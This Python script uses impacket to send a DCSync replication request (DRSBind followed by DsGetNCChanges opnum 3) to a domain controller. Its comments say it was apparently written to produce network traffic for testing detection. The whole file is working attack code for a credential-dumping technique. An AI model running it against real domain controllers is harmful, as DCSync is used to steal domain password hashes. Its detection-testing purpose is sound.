#!/usr/bin/env python3
# Emit a DRSUAPI bind + IDL_DRSGetNCChanges (opnum 3) on ONE ncacn_ip_tcp connection, the exact
# DCSync replication request (T1003.006). impacket secretsdump against Samba fails parsing the
# DsCrackNames/DomainControllerInfo reply before it reaches opnum 3, so this sends opnum 3 directly
# (the server may reject it; the request PDU on the wire is the detection marker). Auth level is a
# parameter: PRIVACY (sealed) or INTEGRITY (sign-only, cleartext stub).
import sys, logging
from impacket.dcerpc.v5 import transport, drsuapi, epm
from impacket.dcerpc.v5.dtypes import NULL
from impacket.dcerpc.v5.rpcrt import (RPC_C_AUTHN_LEVEL_PKT_PRIVACY,
    RPC_C_AUTHN_LEVEL_PKT_INTEGRITY, DCERPCException)

def main():
    dc_ip, realm, user, pw, level = sys.argv[1], sys.argv[2], sys.argv[3], sys.argv[4], sys.argv[5]
    base = ",".join("DC=" + p for p in realm.lower().split("."))
    authlvl = RPC_C_AUTHN_LEVEL_PKT_PRIVACY if level == "privacy" else RPC_C_AUTHN_LEVEL_PKT_INTEGRITY
    sb = epm.hept_map(dc_ip, drsuapi.MSRPC_UUID_DRSUAPI, protocol="ncacn_ip_tcp")
    print("[drs] endpoint", sb, "auth", level)
    rpc = transport.DCERPCTransportFactory(sb)
    rpc.set_credentials(user, pw, realm, "", "", None)
    dce = rpc.get_dce_rpc()
    dce.set_auth_level(authlvl)
    dce.connect()
    dce.bind(drsuapi.MSRPC_UUID_DRSUAPI)
    print("[drs] DRSUAPI bind OK")
    # DRSBind (verbatim from impacket secretsdump RemoteOperations.__connectDrds)
    req = drsuapi.DRSBind()
    req["puuidClientDsa"] = drsuapi.NTDSAPI_CLIENT_GUID
    drs = drsuapi.DRS_EXTENSIONS_INT()
    drs["cb"] = len(drs)
    drs["dwFlags"] = (drsuapi.DRS_EXT_GETCHGREQ_V6 | drsuapi.DRS_EXT_GETCHGREPLY_V6 |
                      drsuapi.DRS_EXT_GETCHGREQ_V8 | drsuapi.DRS_EXT_STRONG_ENCRYPTION)
    drs["SiteObjGuid"] = drsuapi.NULLGUID
    drs["Pid"] = 0; drs["dwReplEpoch"] = 0; drs["dwFlagsExt"] = 0
    drs["ConfigObjGUID"] = drsuapi.NULLGUID; drs["dwExtCaps"] = 0xffffffff
    req["pextClient"]["cb"] = len(drs)
    req["pextClient"]["rgb"] = list(drs.getData())
    resp = dce.request(req)
    hDrs = resp["phDrs"]
    print("[drs] DRSBind OK, handle acquired")
    # DsGetNCChanges (opnum 3) for the domain NC head
    ncchg = drsuapi.DRSGetNCChanges()
    ncchg["hDrs"] = hDrs
    ncchg["dwInVersion"] = 8
    ncchg["pmsgIn"]["tag"] = 8
    v8 = ncchg["pmsgIn"]["V8"]
    v8["uuidDsaObjDest"] = drsuapi.NULLGUID
    v8["uuidInvocIdSrc"] = drsuapi.NULLGUID
    dsname = drsuapi.DSNAME()
    dsname["SidLen"] = 0
    dsname["Guid"] = drsuapi.NULLGUID
    dsname["Sid"] = ""
    dsname["NameLen"] = len(base)
    dsname["StringName"] = (base + "\x00")
    dsname["structLen"] = len(dsname.getData())
    v8["pNC"] = dsname
    v8["usnvecFrom"]["usnHighObjUpdate"] = 0
    v8["usnvecFrom"]["usnHighPropUpdate"] = 0
    v8["pUpToDateVecDest"] = NULL
    v8["pPartialAttrSet"] = NULL
    v8["pPartialAttrSetEx1"] = NULL
    v8["PrefixTableDest"]["PrefixCount"] = 0
    v8["PrefixTableDest"]["pPrefixEntry"] = NULL
    v8["ulFlags"] = drsuapi.DRS_INIT_SYNC | drsuapi.DRS_WRIT_REP
    v8["cMaxObjects"] = 1
    v8["cMaxBytes"] = 0
    v8["ulExtendedOp"] = drsuapi.EXOP_REPL_OBJ
    try:
        dce.request(ncchg)
        print("[drs] DsGetNCChanges (opnum 3) replied")
    except DCERPCException as e:
        print("[drs] DsGetNCChanges (opnum 3) sent; server rejected:", repr(e))
    except Exception as e:
        print("[drs] DsGetNCChanges (opnum 3) attempt:", repr(e))

if __name__ == "__main__":
    logging.disable(logging.CRITICAL)
    try:
        main()
    except Exception as e:
        print("[drs] error:", repr(e)); sys.exit(0)